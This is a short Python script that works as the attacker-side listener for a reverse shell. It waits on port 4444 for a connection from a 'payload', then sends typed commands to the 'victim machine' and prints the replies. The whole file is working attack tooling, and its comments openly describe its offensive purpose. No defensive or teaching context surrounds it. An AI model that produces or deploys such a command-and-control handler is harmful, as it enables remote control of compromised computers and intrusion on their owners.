import socket

# Configuration
HOST = '0.0.0.0'  # Listen on all network interfaces
PORT = 4444       # Port to match the payload

def start_listener():
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind((HOST, PORT))
        s.listen(1)
        print(f"[*] Listening on {HOST}:{PORT}...")
        
        conn, addr = s.accept()
        print(f"[+] Connection established from {addr[0]}:{addr[1]}")
        
        with conn:
            while True:
                # Get command input from the attacker terminal
                command = input("shell> ")
                if not command.strip():
                    continue
                
                # Send command to the payload
                conn.send(command.encode('utf-8'))
                
                if command.lower() == 'exit':
                    break
                
                # Receive and print the response from the victim machine
                response = conn.recv(4096).decode('utf-8', errors='ignore')
                print(response)

if __name__ == "__main__":
    start_listener()
